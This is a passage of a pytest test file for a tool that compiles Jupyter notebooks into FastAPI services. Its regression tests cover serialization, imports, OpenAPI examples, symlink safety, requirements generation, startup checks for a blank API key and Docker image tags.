def test_compiler_pipeline_generated_app_serializes_timezone_aware_pandas_series_and_index(tmp_path):
    """A tz-aware datetime Series/Index (DatetimeTZDtype, kind 'M') hit
    numpy.datetime_data(), which rejects that dtype: the endpoint answered
    500 "not JSON-serializable" for a perfectly ordinary pandas result."""
    pytest.importorskip("pandas")

    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "import pandas as pd\n"
                            "def as_series():\n"
                            "    return pd.Series(pd.to_datetime(['2020-01-01 10:00']).tz_localize('UTC'))\n"
                            "def as_index():\n"
                            "    return pd.to_datetime(['2020-01-01 10:00']).tz_localize('UTC')\n"
                            "def naive():\n"
                            "    return pd.Series(pd.to_datetime(['2020-01-01 10:00']))\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

r = client.post("/as_series", json={{}}, headers=headers)
assert r.status_code == 200, r.text
assert r.json() == {{"result": {{"0": "2020-01-01T10:00:00+00:00"}}}}, r.json()

r = client.post("/as_index", json={{}}, headers=headers)
assert r.status_code == 200, r.text
assert r.json() == {{"result": ["2020-01-01T10:00:00+00:00"]}}, r.json()

r = client.post("/naive", json={{}}, headers=headers)
assert r.status_code == 200, r.text
assert r.json() == {{"result": {{"0": "2020-01-01T10:00:00"}}}}, r.json()

print("TZ_AWARE_SERIES_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=120,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "TZ_AWARE_SERIES_OK" in proc.stdout


def test_compiler_pipeline_generated_app_still_imports_after_its_directory_is_renamed(tmp_path):
    """app.py imported its runtime as `<compiled-dir-name>.runtime...`, so
    renaming or moving the output directory (and starting it from a
    different working directory) failed with ModuleNotFoundError."""

    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": "def add(a: int, b: int) -> int:\n    return a + b\n",
                    }
                ],
            }
        ),
        encoding="utf-8",
    )
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()

    script = f"""
import os, sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, {str(workdir / "first_name")!r})
os.rename({str(workdir / "first_name")!r}, {str(workdir / "second_name")!r})
for name in [m for m in sys.modules if m.startswith("first_name")]:
    del sys.modules[name]

os.chdir({str(elsewhere)!r})
sys.path.insert(0, {str(workdir)!r})

from second_name.app import app
from fastapi.testclient import TestClient

r = TestClient(app).post(
    "/add", json={{"a": 1, "b": 2}}, headers={{"X-API-Key": "notebook-to-api-dev-key"}}
)
assert r.status_code == 200 and r.json() == {{"result": 3}}, r.text

print("RENAMED_DIR_IMPORT_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(elsewhere),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "RENAMED_DIR_IMPORT_OK" in proc.stdout


def test_compiler_pipeline_openapi_examples_are_accepted_by_their_own_endpoints(tmp_path):
    """The OpenAPI example for a complex / Fraction / IPv4 / IPv6 parameter
    was the generic "string", which the endpoint's own validation rejected
    with a 422 -- Swagger's pre-filled "Try it out" body, and the curl and
    Postman exports, failed on first use."""

    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "import ipaddress\n"
                            "from fractions import Fraction\n"
                            "def f_complex(v: complex): return 1\n"
                            "def f_fraction(v: Fraction): return 1\n"
                            "def f_ip(v: ipaddress.IPv4Address): return 1\n"
                            "def f_ip6(v: ipaddress.IPv6Address): return 1\n"
                            "def f_net(v: ipaddress.IPv4Network): return 1\n"
                            "def f_net6(v: ipaddress.IPv6Network): return 1\n"
                            "def f_int(v: int): return 1\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys
sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
schema = app.openapi()
checked = 0
for path, item in schema["paths"].items():
    if not path.startswith("/f_"):
        continue
    ref = item["post"]["requestBody"]["content"]["application/json"]["schema"]["$ref"]
    example = schema["components"]["schemas"][ref.split("/")[-1]]["example"]
    r = client.post(path, json=example, headers=headers)
    assert r.status_code == 200, (path, example, r.text)
    checked += 1
assert checked == 7, checked

print("OPENAPI_EXAMPLES_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OPENAPI_EXAMPLES_OK" in proc.stdout


def test_recompile_does_not_write_through_a_symlinked_output_file(tmp_path):
    """Recompiling into a directory where app.py (or runtime/) was a symlink
    wrote through the link and replaced the file it pointed at -- here a
    user's own notes file kept outside the project."""
    import shutil

    if not hasattr(os, "symlink"):
        pytest.skip("symlinks unavailable")

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))
    output_dir = tmp_path / "svc"
    compile_notebook(str(notebook_path), str(output_dir))

    precious = tmp_path / "precious.txt"
    precious.write_text("PRECIOUS", encoding="utf-8")
    (output_dir / "app.py").unlink()
    try:
        os.symlink(precious, output_dir / "app.py")
    except OSError:
        pytest.skip("cannot create symlinks here")

    external_runtime = tmp_path / "external_runtime"
    shutil.move(str(output_dir / "runtime"), str(external_runtime))
    os.symlink(external_runtime, output_dir / "runtime")
    marker = external_runtime / "notebook_module.py"
    marker.write_text("# user-owned\n", encoding="utf-8")

    compile_notebook(str(notebook_path), str(output_dir))

    assert precious.read_text(encoding="utf-8") == "PRECIOUS"
    assert marker.read_text(encoding="utf-8") == "# user-owned\n"
    assert not (output_dir / "app.py").is_symlink()
    assert not (output_dir / "runtime").is_symlink()
    assert "FastAPI" in (output_dir / "app.py").read_text(encoding="utf-8")
    assert (output_dir / "runtime" / "notebook_module.py").is_file()


def test_failed_compile_removes_only_the_files_it_created_and_the_retry_succeeds(
    tmp_path, monkeypatch
):
    """A compile that failed after writing app.py & co. left a project that
    looked finished but had no .compile_metadata.json, and the next compile
    of the same directory was refused as overwriting foreign files."""
    import backend.compiler as compiler_module

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("def add(a: int, b: int) -> int:\n    return a + b\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))
    output_dir = tmp_path / "svc"
    output_dir.mkdir()
    (output_dir / "notes.txt").write_text("mine", encoding="utf-8")

    real_readme = compiler_module.generate_readme

    def failing_readme(*args, **kwargs):
        raise RuntimeError("readme generation failed")

    monkeypatch.setattr(compiler_module, "generate_readme", failing_readme)
    with pytest.raises(RuntimeError, match="readme generation failed"):
        compile_notebook(str(notebook_path), str(output_dir))

    assert sorted(p.name for p in output_dir.iterdir()) == ["notes.txt"]
    assert (output_dir / "notes.txt").read_text(encoding="utf-8") == "mine"

    monkeypatch.setattr(compiler_module, "generate_readme", real_readme)
    compile_notebook(str(notebook_path), str(output_dir))
    assert (output_dir / "app.py").is_file()
    assert (output_dir / ".compile_metadata.json").is_file()
    assert (output_dir / "notes.txt").read_text(encoding="utf-8") == "mine"

    # A failed recompile of a finished project keeps what was already there.
    monkeypatch.setattr(compiler_module, "generate_readme", failing_readme)
    with pytest.raises(RuntimeError):
        compile_notebook(str(notebook_path), str(output_dir))
    assert (output_dir / "app.py").is_file()
    assert (output_dir / ".compile_metadata.json").is_file()

    # ... and the directory can still be recompiled afterwards.
    monkeypatch.setattr(compiler_module, "generate_readme", real_readme)
    compile_notebook(str(notebook_path), str(output_dir))
    assert (output_dir / ".compile_metadata.json").is_file()
    assert not (output_dir / ".compile_incomplete").exists()


def test_requirements_name_the_azure_sdk_distributions_instead_of_the_bare_azure_package(tmp_path):
    """`import azure.storage.blob` / `from azure.identity import ...` went into
    requirements.txt as the obsolete "azure" meta-package, so the actual SDK
    packages were never installed. A bare `import azure` names nothing."""
    import re

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import azure.storage.blob\n"
            "from azure.identity import DefaultAzureCredential\n"
            "from azure.keyvault.secrets import SecretClient\n"
            "from azure.storage import queue\n"
            "from azure import functions\n"
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))
    output_dir = tmp_path / "svc"

    compile_notebook(str(notebook_path), str(output_dir))

    lines = (output_dir / "requirements.txt").read_text(encoding="utf-8").splitlines()
    names = {re.split(r"[=<>~! ]", line, maxsplit=1)[0].lower() for line in lines if line}
    assert {
        "azure-storage-blob", "azure-identity", "azure-keyvault-secrets",
        "azure-storage-queue", "azure-functions",
    } <= names
    assert "azure" not in names


def test_azure_distribution_for_module_maps_namespaces_and_ignores_bare_azure():
    from backend.parser.ast_parser import azure_distribution_for_module as dist

    assert dist("azure.storage.blob.aio") == "azure-storage-blob"
    assert dist("azure.identity") == "azure-identity"
    assert dist("azure.ai.ml.entities") == "azure-ai-ml"
    assert dist("azure.mgmt.compute") == "azure-mgmt-compute"
    assert dist("azure.cosmos") == "azure-cosmos"
    assert dist("azure") is None
    assert dist("azure.storage") is None
    assert dist("azurerm.x") is None


@pytest.mark.skipif(not hasattr(os, "symlink"), reason="needs symlinks")
def test_local_package_symlink_pointing_outside_is_not_shipped_into_the_output(tmp_path):
    """`pkg/leak.txt -> ../../private/secret.txt` was followed by copytree,
    so the secret ended up in runtime/ and in the Docker image. A symlink
    that stays inside the package is still shipped."""
    notebook_dir = tmp_path / "nbdir"
    package = notebook_dir / "pkg"
    package.mkdir(parents=True)
    private = tmp_path / "private"
    private.mkdir()
    (private / "secret.txt").write_text("TOPSECRET", encoding="utf-8")
    (package / "__init__.py").write_text("X = 1\n", encoding="utf-8")
    (package / "real.txt").write_text("ok", encoding="utf-8")
    (package / "leak.txt").symlink_to(private / "secret.txt")
    (package / "leakdir").symlink_to(private, target_is_directory=True)
    (package / "inside.txt").symlink_to("real.txt")

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell("import pkg\ndef f(a: int) -> int:\n    return pkg.X + a\n")
    )
    notebook_path = notebook_dir / "nb.ipynb"
    nbformat.write(notebook, str(notebook_path))
    output_dir = tmp_path / "out" / "svc"

    compile_notebook(str(notebook_path), str(output_dir))

    shipped = output_dir / "runtime" / "pkg"
    assert (shipped / "__init__.py").is_file()
    assert (shipped / "real.txt").read_text(encoding="utf-8") == "ok"
    assert (shipped / "inside.txt").read_text(encoding="utf-8") == "ok"
    assert not (shipped / "leak.txt").exists()
    assert not (shipped / "leakdir").exists()
    assert "TOPSECRET" not in "".join(
        p.read_text(encoding="utf-8", errors="ignore")
        for p in output_dir.rglob("*") if p.is_file()
    )


def test_function_raising_cancellederror_or_generatorexit_returns_500_with_detail(tmp_path):
    """Confirmed before this: BaseException-only errors other than
    SystemExit/KeyboardInterrupt escaped the call shield, so a notebook
    function raising asyncio.CancelledError (e.g. task.result() on a cancelled
    task) or GeneratorExit answered a bare 500 with no detail. They are now
    reported like sys.exit(), and the app keeps serving."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    sources = [
        "import asyncio\ndef cancelled(n: int):\n    raise asyncio.CancelledError()\n",
        "def genexit(n: int):\n    raise GeneratorExit()\n",
        "def ok(n: int):\n    return n\n",
    ]
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [
                {"cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [], "source": src}
                for src in sources
            ],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}
for name, exc in (("cancelled", "CancelledError"), ("genexit", "GeneratorExit")):
    resp = client.post("/" + name, json={{"n": 1}}, headers=headers)
    assert resp.status_code == 500, (name, resp.status_code, resp.text)
    assert exc in resp.json()["detail"], (name, resp.text)
assert client.post("/ok", json={{"n": 4}}, headers=headers).json() == {{"result": 4}}
print("BASE_EXC_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "BASE_EXC_E2E_OK" in proc.stdout


@pytest.mark.parametrize("blank_key", ["", "   ", " , ,"])
def test_generated_app_refuses_to_start_with_a_blank_api_key(tmp_path, blank_key):
    """Confirmed before this: NOTEBOOK_API_KEY set to an empty/blank value (a
    blank line in .env, an unset CI secret) is not "unset", so no key was
    accepted and the app started fine but answered every request 401 with no
    hint why. It now fails at startup naming the variable; an unset variable
    still falls back to the default key."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()
    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4, "nbformat_minor": 5, "metadata": {},
            "cells": [{"cell_type": "code", "execution_count": None, "metadata": {},
                       "outputs": [], "source": "def ok(n: int):\n    return n\n"}],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")
import generated.app
print("STARTED")
"""
    env = {**os.environ, "NOTEBOOK_API_KEY": blank_key}
    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60, env=env,
    )
    assert proc.returncode != 0
    assert "STARTED" not in proc.stdout
    assert "NOTEBOOK_API_KEY is set but contains no key" in proc.stderr

    env.pop("NOTEBOOK_API_KEY")
    proc = subprocess.run(
        [sys.executable, "-c", script], cwd=str(workdir),
        capture_output=True, text=True, timeout=60, env=env,
    )
    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "STARTED" in proc.stdout


def test_compose_public_url_follows_port_and_env_example_does_not_pin_it():
    """Confirmed before this: docker-compose.yml defaulted
    NOTEBOOK_API_PUBLIC_URL to http://localhost:8000 whatever PORT was, and
    .env.example (copied to .env) pinned that same value, so with PORT=9000
    Swagger UI's "Try it out" still called port 8000."""
    env_vars = [
        {"name": "NOTEBOOK_API_PUBLIC_URL", "default": "http://localhost:8000", "description": "Public URL."},
        {"name": "NOTEBOOK_API_KEY", "default": "dev-key", "description": "Key."},
    ]

    compose = docker_compose_content("myapp", env_vars)
    assert "NOTEBOOK_API_PUBLIC_URL=${NOTEBOOK_API_PUBLIC_URL:-http://localhost:${PORT:-8000}}" in compose
    assert "NOTEBOOK_API_KEY=${NOTEBOOK_API_KEY:?set NOTEBOOK_API_KEY in .env or your shell, for example from openssl rand -hex 32}" in compose

    env_example = env_example_content(env_vars)
    assert "\nNOTEBOOK_API_PUBLIC_URL=" not in env_example
    assert "# NOTEBOOK_API_PUBLIC_URL=http://localhost:8000" in env_example
    assert "\n# NOTEBOOK_API_KEY=\n" in env_example


def test_function_defined_under_main_guard_is_not_exposed_as_a_broken_endpoint(tmp_path):
    """A function defined inside `if __name__ == "__main__":` got a route, but
    the generated app imports the notebook as a module so that block never
    runs: POST /e answered 500 "module has no attribute 'e'". It must have no
    route and be reported as skipped; the `else` branch does run."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def a(n: int):\n    return n + 1\n"
            "if __name__ == '__main__':\n    def e():\n        return 1\n"
            "else:\n    def g():\n        return 2\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    from backend.parser.ast_parser import extract_skipped_functions_from_code

    skipped = extract_skipped_functions_from_code(notebook.cells[0].source)
    assert [s["name"] for s in skipped] == ["e"]
    assert "__main__" in skipped[0]["reason"]

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/e", json={{}}, headers=headers).status_code == 404
assert client.post("/a", json={{"n": 1}}, headers=headers).json() == {{"result": 2}}
assert client.post("/g", json={{}}, headers=headers).json() == {{"result": 2}}

print("MAIN_GUARD_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "MAIN_GUARD_OK" in proc.stdout


@pytest.mark.parametrize(
    "name",
    ["BaseModel", "Response", "JSONResponse", "functools", "inspect", "anyio"],
)
def test_function_named_like_an_import_the_generated_app_reads_is_rejected(tmp_path, name):
    """A notebook function named like one of these imports replaced it in the
    generated module: `BaseModel` made /openapi.json answer 500, `Response`
    broke importing the app, and `JSONResponse`/`functools`/`inspect`/`anyio`
    made every endpoint answer 500. compile_notebook must fail loudly."""
    from backend.generator.api_generator import ReservedFunctionNameError

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(f"def {name}(x: int) -> int:\n    return x\n")
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    with pytest.raises(ReservedFunctionNameError, match=name):
        compile_notebook(str(notebook_path), str(tmp_path / "generated"))


@pytest.mark.parametrize(
    "annotation",
    ["Callable[[int], int]", "IO", "Sized", "ContextManager[int]", "NoReturn"],
)
def test_typing_annotation_pydantic_cannot_model_does_not_break_the_app(tmp_path, annotation):
    """`cb: Callable[[int], int]` made GET /openapi.json -- so /docs and every
    SDK export -- answer 500 ("Cannot generate a JsonSchema for
    core_schema.CallableSchema"); `IO`, `Sized`, `ContextManager[int]` and
    `NoReturn` failed importing the whole app. Such a parameter must degrade
    to an untyped field and leave the other parameters working."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "from typing import *\n"
            f"def f(cb: {annotation} = None, y: int = 2) -> int:\n    return y\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.get("/openapi.json").status_code == 200
ok = client.post("/f", json={{"y": 5}}, headers=headers)
assert ok.status_code == 200 and ok.json() == {{"result": 5}}, ok.text
assert client.post("/f", json={{"y": "x"}}, headers=headers).status_code == 422

print("TYPING_ANNOTATION_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "TYPING_ANNOTATION_OK" in proc.stdout


def test_function_with_no_required_parameter_accepts_a_post_without_a_body(tmp_path):
    """`curl -X POST /status` answered 422 "Field required" for the request
    body itself, even for `def status():` or `def run(n: int = 1)` that have
    nothing required to send. A function with a required parameter must keep
    answering 422 for a missing body."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def status():\n    return 'ok'\n\n"
            "def run(n: int = 1, *rest: int):\n    return n\n\n"
            "def need(n: int):\n    return n\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/status", headers=headers).json() == {{"result": "ok"}}
assert client.post("/status", json={{}}, headers=headers).json() == {{"result": "ok"}}
assert client.post("/run", headers=headers).json() == {{"result": 1}}
assert client.post("/run", json={{"n": 4}}, headers=headers).json() == {{"result": 4}}
assert client.post("/need", headers=headers).status_code == 422
assert client.post("/need", json={{"n": 2}}, headers=headers).json() == {{"result": 2}}
assert client.get("/openapi.json").status_code == 200

print("OPTIONAL_BODY_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OPTIONAL_BODY_OK" in proc.stdout


def test_future_import_in_a_later_cell_does_not_break_the_generated_app(tmp_path):
    """Notebook cells are joined into one module, so `from __future__ import
    annotations` in any cell but the first ended up mid-file: the generated
    runtime/notebook_module.py was a SyntaxError and the app failed to import
    ("from __future__ imports must occur at the beginning of the file")."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(nbformat.v4.new_code_cell("import os\nx = 3"))
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "from __future__ import annotations\n"
            "def f(n: int) -> list[int]:\n    return [n * x]\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

response = client.post("/f", json={{"n": 2}}, headers=headers)
assert response.status_code == 200 and response.json() == {{"result": [6]}}, response.text

print("FUTURE_IMPORT_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "FUTURE_IMPORT_OK" in proc.stdout


def test_default_taken_from_a_name_is_the_value_bound_when_the_function_was_defined(tmp_path):
    """`def f(n: int = DEFAULT)` followed by `DEFAULT = 9` defaults to the
    value DEFAULT had at `def` time (7) in the notebook, but the generated
    request model looked the name up again and defaulted to 9."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "DEFAULT = 7\n"
            "def f(n: int = DEFAULT) -> int:\n    return n\n"
            "DEFAULT = 9\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/f", headers=headers).json() == {{"result": 7}}
assert client.post("/f", json={{"n": 1}}, headers=headers).json() == {{"result": 1}}
assert client.get("/openapi.json").status_code == 200

print("DEF_TIME_DEFAULT_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "DEF_TIME_DEFAULT_OK" in proc.stdout


@pytest.mark.parametrize(
    "call, package",
    [
        ("pd.read_xml(p)", "lxml"),
        ("df.style.format()", "jinja2"),
        ("df.to_latex()", "jinja2"),
        ("df.to_hdf('x.h5', key='k')", "tables"),
        ("df.plot(kind='bar')", "matplotlib"),
        ("df.plot.scatter(x='a', y='b')", "matplotlib"),
        ("df['a'].hist()", "matplotlib"),
    ],
)
def test_more_pandas_calls_add_their_optional_packages_to_requirements(call, package):
    """`df.plot()`, `read_xml`, `.style`, `to_latex` and the HDF methods raise
    ImportError ("Missing optional dependency" / "matplotlib is required")
    in the container because pandas does not install these packages and the
    notebook never imports them by name."""
    from backend.compiler import extract_third_party_imports

    cells = [
        "import pandas as pd\n"
        f"def f(p: str):\n    df = pd.DataFrame()\n    return {call}\n"
    ]
    assert package in extract_third_party_imports(cells)

    # Without pandas imported, nothing is added.
    assert package not in extract_third_party_imports(
        [f"def f(p, df):\n    return {call}\n"]
    )


def test_parameters_whose_names_collide_after_renaming_each_get_their_own_value(tmp_path):
    """`_x` is stored as the model attribute `p_x`, and `json` as `p_json`, so
    a function that also had a real `p_x` / `p_json` parameter mapped both to
    one field: `def f(_x=1, p_x=2)` called with {"_x": 10, "p_x": 20}
    received (20, 20), and with defaults (2, 2)."""

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def f(_x=1, p_x=2, json=3, p_json=4, pp_x=5):\n"
            "    return [_x, p_x, json, p_json, pp_x]\n"
        )
    )
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

body = {{"_x": 10, "p_x": 20, "json": 30, "p_json": 40, "pp_x": 50}}
assert client.post("/f", json=body, headers=headers).json() == {{"result": [10, 20, 30, 40, 50]}}
assert client.post("/f", headers=headers).json() == {{"result": [1, 2, 3, 4, 5]}}
assert client.get("/openapi.json").status_code == 200

print("FIELD_COLLISION_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "FIELD_COLLISION_OK" in proc.stdout


@pytest.mark.parametrize(
    "name, expected",
    [
        ("My_App", "my_app:latest"),
        ("_x", "x:latest"),
        ("café", "cafe:latest"),
        ("a___b", "a__b:latest"),
        ("generated", "generated:latest"),
        ("日本", "generated:latest"),
    ],
)
def test_default_image_tag_is_a_valid_docker_reference_for_any_package_name(name, expected):
    """The default `deploy` tag and the kubernetes.yaml image were
    `<dir name lowercased>:latest`, which Docker rejects ("invalid reference
    format") for `_x` (must start with a letter or digit), `café` (ASCII
    only) and `a___b` (at most two underscores in a row)."""
    from backend.cli import _validate_docker_image_tag
    from backend.generator.docker_generator import default_image_tag

    assert default_image_tag(name) == expected
    _validate_docker_image_tag(default_image_tag(name))


def test_kubernetes_manifest_and_deploy_use_the_same_valid_default_image(tmp_path):
    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(nbformat.v4.new_code_cell("def f(n: int):\n    return n\n"))
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "_café"
    compile_notebook(str(notebook_path), str(output_dir))

    manifest = (output_dir / "kubernetes.yaml").read_text(encoding="utf-8")
    assert "image: cafe:unreleased" in manifest

    proc = subprocess.run(
        [sys.executable, "-m", "backend.cli", "deploy", str(notebook_path),
         "--output", str(tmp_path / "_café2"), "--dry-run"],
        cwd=str(PROJECT_ROOT),
        capture_output=True,
        text=True,
        timeout=60,
